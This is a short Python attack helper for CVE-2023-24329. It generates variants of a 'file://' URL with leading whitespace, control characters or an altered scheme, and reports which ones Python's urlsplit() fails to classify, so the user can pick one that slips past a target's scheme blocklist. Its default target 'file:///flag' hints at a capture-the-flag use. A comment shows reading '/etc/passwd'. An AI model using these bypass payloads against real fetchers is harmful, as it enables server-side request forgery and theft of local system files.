"""Check whether a scheme blocklist can be dodged with leading junk.

Older Python (before the CVE-2023-24329 fix) let urlsplit() return an empty
scheme for URLs that start with whitespace or control characters, so a
"block file:// and gopher://" check passed, while the fetcher later stripped
the junk and used the real scheme. This prints what the local parser sees
for each variant, so you can pick one the target's version gets wrong.
"""
import sys
from urllib.parse import urlsplit

PREFIXES = [" ", "\t", "\x00", "\x01", "\x0b", "\x0c", "\x1f", " \t"]


def variants(url):
    for p in PREFIXES:
        yield p + url
    s, rest = url.split(":", 1)
    yield s.upper() + ":" + rest          # FILE:///etc/passwd
    yield s + ":" + rest.lstrip("/")       # file:etc/passwd style


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "file:///flag"
    print(sys.version.split()[0])
    for v in variants(target):
        print(f"{v!r:40} -> scheme={urlsplit(v).scheme!r}")
